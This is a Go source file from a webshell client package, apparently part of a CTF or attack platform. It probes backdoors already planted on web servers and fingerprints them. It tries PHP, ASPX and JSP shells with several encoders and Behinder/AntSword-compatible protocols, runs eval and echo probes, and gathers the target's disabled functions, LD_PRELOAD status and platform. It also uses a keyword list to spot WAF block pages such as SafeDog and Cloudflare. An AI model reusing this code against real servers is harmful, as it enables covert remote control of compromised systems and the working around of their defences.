package webshell

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"strings"
)

// Probe probes a webshell without full auth configuration (plan signature).
// secret is the connection password / parameter name / key.
func Probe(ctx context.Context, rawURL, shellType, secret string, hc *http.Client) (ProbeResult, error) {
	res, _, err := ProbeAuth(ctx, rawURL, shellType, AuthConfig{}, secret, hc)
	return res, err
}

// ProbeAuth probes a webshell and also returns the effective AuthConfig
// (resolved encoder etc.) so callers can persist auto-detected settings.
func ProbeAuth(ctx context.Context, rawURL, shellType string, cfg AuthConfig, secret string, hc *http.Client) (ProbeResult, AuthConfig, error) {
	rawKind := strings.ToLower(strings.TrimSpace(shellType))
	kind := NormalizeType(rawKind)
	if kind == KindSuo5 {
		return ProbeResult{}, cfg, &ProbeError{Kind: "protocol", Detail: "SUO5 端点需由平台 suo5 客户端握手探活"}
	}
	secret = normalizeSecret(kind, secret)
	sentinel := "CTFP_PROBE_" + randomHex(8)

	type candidate struct {
		kind string
		enc  string
	}
	var candidates []candidate
	switch kind {
	case KindAuto, "":
		// Try PHP family first (most common), then ASPX and JSPJS.
		for _, enc := range []string{"raw", "base64", "rot13"} {
			candidates = append(candidates, candidate{KindPHP, enc})
		}
		candidates = append(candidates, candidate{KindBehinderPHP, ""})
		candidates = append(candidates, candidate{KindPHPXor, ""})
		candidates = append(candidates, candidate{KindPHPCmd, ""})
		for _, enc := range []string{"raw", "base64"} {
			candidates = append(candidates, candidate{KindASPX, enc})
		}
		candidates = append(candidates, candidate{KindJSPJS, ""})
		// Platform encrypted shells use a base64 32-byte key as their secret;
		// include them in auto-probe only when the secret has that shape.
		if _, kerr := parseKey(secret); kerr == nil {
			candidates = append(candidates, candidate{KindPHPEnc, ""}, candidate{KindJSPEnc, ""})
		}
	case KindPHP:
		enc := strings.ToLower(strings.TrimSpace(cfg.Encoder))
		if enc == "" || enc == "auto" {
			candidates = []candidate{{KindPHP, "raw"}, {KindPHP, "base64"}, {KindPHP, "rot13"}}
		} else {
			candidates = []candidate{{KindPHP, enc}}
		}
	case KindASPX:
		enc := strings.ToLower(strings.TrimSpace(cfg.Encoder))
		if enc == "" || enc == "auto" {
			candidates = []candidate{{KindASPX, "raw"}, {KindASPX, "base64"}}
		} else {
			candidates = []candidate{{KindASPX, enc}}
		}
	default:
		candidates = []candidate{{kind, ""}}
	}

	var firstErr, blockedErr, lastErr error
	for _, cand := range candidates {
		tcfg := cfg
		if cand.enc != "" {
			tcfg.Encoder = cand.enc
		}
		res, err := probeCandidate(ctx, rawURL, cand.kind, tcfg, secret, sentinel, hc)
		if err == nil {
			// Persist resolved encoder/param defaults without writing secret into auth_json.
			outCfg := cfg
			outCfg.Encoder = tcfg.Encoder
			if outCfg.Encoder == "" {
				outCfg.Encoder = "auto"
			}
			res.ShellKind = cand.kind
			res.Lang = LangFor(cand.kind)
			return res, outCfg, nil
		}
		if lastErr == nil {
			lastErr = err
		}
		var pe *ProbeError
		if errors.As(err, &pe) {
			switch pe.Kind {
			case "unreachable":
				// Network failure is protocol-independent; no point trying more.
				return ProbeResult{}, cfg, pe
			case "blocked":
				if blockedErr == nil {
					blockedErr = pe
				}
			default:
				if firstErr == nil {
					firstErr = pe
				}
			}
		} else if firstErr == nil {
			firstErr = err
		}
	}
	if blockedErr != nil {
		return ProbeResult{}, cfg, blockedErr
	}
	if firstErr != nil {
		return ProbeResult{}, cfg, firstErr
	}
	if lastErr != nil {
		return ProbeResult{}, cfg, lastErr
	}
	return ProbeResult{}, cfg, &ProbeError{Kind: "protocol", Detail: "探针未返回预期回显"}
}

func probeCandidate(ctx context.Context, rawURL, kind string, cfg AuthConfig, secret, sentinel string, hc *http.Client) (ProbeResult, error) {
	res := ProbeResult{ShellKind: kind, Lang: LangFor(kind)}
	client, err := NewClientConfig(kind, rawURL, cfg, secret, hc)
	if err != nil {
		return res, &ProbeError{Kind: "protocol", Detail: err.Error()}
	}
	var out string
	switch kind {
	case KindPHPCmd:
		// echo sentinel via underlying command shell; sentinel is split by quotes
		// on POSIX/Windows? Use plain echo; reflection risk is minimal for cmd shells.
		out, err = client.Exec(ctx, "echo "+sentinel)
	case KindPHP, KindPHPXor, KindBehinderPHP, KindPHPEnc:
		// Use the raw sender path (not Exec) to avoid command-function checks.
		out, err = evalProbe(ctx, kind, rawURL, cfg, secret, hc, phpProbeCode(sentinel))
	case KindASPX:
		out, err = evalRaw(ctx, kind, rawURL, cfg, secret, hc, aspxProbeCode(sentinel))
	case KindJSPJS, KindJSP:
		out, err = evalRaw(ctx, kind, rawURL, cfg, secret, hc, jspjsProbeCode(sentinel))
	case KindJSPEnc:
		out, err = client.Eval(ctx, jspEncProbeCode(sentinel))
	default:
		return res, &ProbeError{Kind: "protocol", Detail: "不支持的探测类型: " + kind}
	}
	if err != nil {
		return res, classifyProbeError(err, out)
	}
	if !strings.Contains(out, sentinel) {
		return res, classifyMismatch(out)
	}
	if kind == KindPHP || kind == KindPHPXor || kind == KindBehinderPHP || kind == KindPHPEnc {
		res.Functions = []string{}
		// Optional metadata second pass; failure here does not fail the probe.
		if info, ierr := evalProbe(ctx, kind, rawURL, cfg, secret, hc, phpInfoCode()); ierr == nil {
			var meta struct {
				Functions        []string `json:"functions"`
				DisableFunctions string   `json:"disable_functions"`
				LdPreload        string   `json:"ld_preload"`
				Platform         string   `json:"platform"`
			}
			if jerr := parsePHPJSON(info, &meta); jerr == nil {
				res.Functions = meta.Functions
				res.DisableFunctions = splitCSV(meta.DisableFunctions)
				res.LdPreload = strings.TrimSpace(meta.LdPreload) != ""
				switch strings.ToLower(strings.TrimSpace(meta.Platform)) {
				case "windows":
					res.Platform = "windows"
				case "darwin":
					res.Platform = "darwin"
				case "linux":
					res.Platform = "linux"
				}
			}
		}
		if res.Functions == nil {
			res.Functions = []string{}
		}
	} else if kind == KindJSPJS || kind == KindJSP {
		res.Functions = []string{"eval", "exec"}
	}
	if tid := detectTool(kind); tid != "" {
		res.Message = "探活成功（" + tid + " 兼容协议）"
	} else {
		res.Message = "探活成功"
	}
	if kind == KindPHP || kind == KindASPX {
		if enc := strings.ToLower(strings.TrimSpace(cfg.Encoder)); enc != "" && enc != "auto" {
			res.Encoder = enc
		}
	}
	return res, nil
}

// evalProbe sends PHP code through the raw sender (without Exec function checks).
func evalProbe(ctx context.Context, kind, rawURL string, cfg AuthConfig, secret string, hc *http.Client, code string) (string, error) {
	effective := normalizeAuth(kind, cfg, secret)
	t, err := newTransport(rawURL, hc, cfg.Headers)
	if err != nil {
		return "", err
	}
	var sender phpSender
	switch kind {
	case KindPHP:
		enc := effective.Encoder
		if enc == "auto" || enc == "" {
			enc = "raw"
		}
		sender = &phpEvalClient{t: t, param: effective.Param, enc: enc}
	case KindPHPXor:
		sender = &behinderXORClient{t: t, key: BehinderKey(normalizeSecret(kind, secret))}
	case KindBehinderPHP:
		sender = &behinderAESClient{t: t, key: BehinderKey(normalizeSecret(kind, secret))}
	case KindPHPEnc:
		key, kerr := parseKey(normalizeSecret(kind, secret))
		if kerr != nil {
			return "", kerr
		}
		sender = &encryptedPHPClient{t: t, key: key}
	default:
		return "", fmt.Errorf("unsupported probe kind %s", kind)
	}
	return sender.sendPHP(ctx, code)
}

func evalRaw(ctx context.Context, kind, rawURL string, cfg AuthConfig, secret string, hc *http.Client, code string) (string, error) {
	client, err := NewClientConfig(kind, rawURL, cfg, secret, hc)
	if err != nil {
		return "", err
	}
	return client.Eval(ctx, code)
}

func detectTool(kind string) string {
	switch kind {
	case KindPHP, KindASPX, KindJSPJS:
		return "AntSword"
	case KindBehinderPHP, KindPHPXor:
		return "Behinder"
	case KindPHPEnc, KindJSPEnc:
		return "Pojun"
	}
	return ""
}

func splitCSV(s string) []string {
	var out []string
	for _, p := range strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == ' ' || r == '\n' || r == '\t' }) {
		p = strings.TrimSpace(p)
		if p != "" {
			out = append(out, p)
		}
	}
	return out
}

func isBlockStatus(status int) bool {
	switch status {
	case http.StatusUnauthorized, http.StatusForbidden, http.StatusNotAcceptable,
		http.StatusTooManyRequests, http.StatusUnavailableForLegalReasons, http.StatusServiceUnavailable:
		return true
	}
	return false
}

var wafKeywords = []string{
	"安全狗", " safedog", "safedog", "d盾", "d_safe", "云锁", "云盾", "waf", "防火墙",
	"拦截", "request blocked", "access denied", "forbidden", "cloudflare", "not acceptable",
	"has been blocked", "intercept", "sql injection", "xss",
}

func looksBlocked(body string) bool {
	low := strings.ToLower(body)
	for _, k := range wafKeywords {
		if strings.Contains(low, k) {
			return true
		}
	}
	return false
}

func classifyProbeError(err error, body string) error {
	var se *httpStatusError
	if errors.As(err, &se) {
		snip := snippet(se.Body, 160)
		if isBlockStatus(se.Status) || looksBlocked(se.Body) {
			return &ProbeError{Kind: "blocked", HTTPStatus: se.Status, Detail: fmt.Sprintf("HTTP %d", se.Status), Snippet: snip}
		}
		return &ProbeError{Kind: "http", HTTPStatus: se.Status, Detail: fmt.Sprintf("HTTP %d", se.Status), Snippet: snip}
	}
	if body != "" && looksBlocked(body) {
		return &ProbeError{Kind: "blocked", Detail: "响应特征命中 WAF/拦截页", Snippet: snippet(body, 160)}
	}
	return &ProbeError{Kind: "unreachable", Detail: err.Error()}
}

func classifyMismatch(resp string) error {
	if resp != "" && looksBlocked(resp) {
		return &ProbeError{Kind: "blocked", Detail: "响应特征命中 WAF/拦截页", Snippet: snippet(resp, 160)}
	}
	if strings.Contains(resp, "eval()'d code") || strings.Contains(resp, "Parse error") || strings.Contains(resp, "syntax error") {
		return &ProbeError{Kind: "protocol", Detail: "目标已执行但探针语法不兼容（可能是 shell 类型/编码器选择错误）", Snippet: snippet(resp, 160)}
	}
	return &ProbeError{Kind: "protocol", Detail: "未收到探针回显（shell 类型、参数名或编码器可能不匹配）", Snippet: snippet(resp, 160)}
}
